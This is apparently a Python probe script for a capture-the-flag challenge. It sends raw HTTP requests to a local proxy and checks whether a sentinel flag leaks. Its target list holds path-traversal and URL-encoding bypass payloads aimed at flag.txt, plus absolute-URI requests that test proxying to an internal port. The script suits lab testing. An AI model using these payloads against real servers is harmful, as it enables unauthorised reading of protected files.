#!/usr/bin/env python3
from __future__ import annotations

import hashlib
import json
import socket
import time
from pathlib import Path


ROOT = Path(__file__).resolve().parent
SENTINEL = "r3ctf{LOCAL_SENTINEL_FLAG_PRESENT_PROBE}"


def request(target: str, method: str = "GET") -> dict[str, object]:
    raw = f"{method} {target} HTTP/1.1\r\nHost: localhost\r\nAccept: */*\r\nConnection: close\r\n\r\n"
    with socket.create_connection(("127.0.0.1", 8080), timeout=5) as s:
        s.settimeout(5)
        s.sendall(raw.encode("latin1"))
        data = b""
        while b"\r\n\r\n" not in data:
            chunk = s.recv(65536)
            if not chunk:
                break
            data += chunk
        if b"\r\n\r\n" in data:
            head, body = data.split(b"\r\n\r\n", 1)
        else:
            head, body = data, b""
        headers: dict[str, str] = {}
        for line in head.split(b"\r\n")[1:]:
            if b":" in line:
                k, v = line.split(b":", 1)
                headers[k.decode("latin1").lower()] = v.strip().decode("latin1")
        n = int(headers.get("content-length", "0") or "0")
        while len(body) < n:
            chunk = s.recv(65536)
            if not chunk:
                break
            body += chunk
    status_line = head.split(b"\r\n", 1)[0].decode("latin1", "replace")
    parts = status_line.split(" ", 2)
    body = body[:n]
    text = body.decode("utf-8", "replace")
    return {
        "status": int(parts[1]) if len(parts) > 1 and parts[1].isdigit() else 0,
        "reason": parts[2] if len(parts) > 2 else "",
        "content_type": headers.get("content-type"),
        "cache": headers.get("x-p1groxy-cache"),
        "location": headers.get("location"),
        "sha256": hashlib.sha256(body).hexdigest(),
        "body_len": len(body),
        "prefix": text[:240],
        "has_sentinel": SENTINEL in text,
        "has_flagish": "r3ctf{" in text or "R3CTF{" in text,
    }


def wait_ready() -> None:
    deadline = time.time() + 20
    while time.time() < deadline:
        try:
            if request("/healthz")["status"] == 200:
                return
        except Exception:
            pass
        time.sleep(0.4)
    raise SystemExit("not ready")


def main() -> None:
    wait_ready()
    targets = [
        "/flag.txt",
        "/%66lag.txt",
        "/flag.txt/",
        "/./flag.txt",
        "//flag.txt",
        "/%2fflag.txt",
        "/%252fflag.txt",
        "/static/../../../../flag.txt",
        "/static/%2e%2e/%2e%2e/%2e%2e/%2e%2e/flag.txt",
        "/static/app.css/../../../../flag.txt",
        "/static/app.css%2f..%2f..%2f..%2f..%2fflag.txt",
        "/static/app.css/..%2f..%2f..%2f..%2fflag.txt",
        "/edge/routing/../../../../flag.txt",
        "http://127.0.0.1:15081/flag.txt",
        "http://example.invalid/flag.txt",
    ]
    rows = []
    for target in targets:
        rows.append({"target": target, "response": request(target)})
    out = {"sentinel": SENTINEL, "rows": rows, "generated_at": int(time.time())}
    (ROOT / "flag_present_results.json").write_text(json.dumps(out, indent=2, sort_keys=True))
    print(json.dumps(out, indent=2, sort_keys=True))


if __name__ == "__main__":
    main()
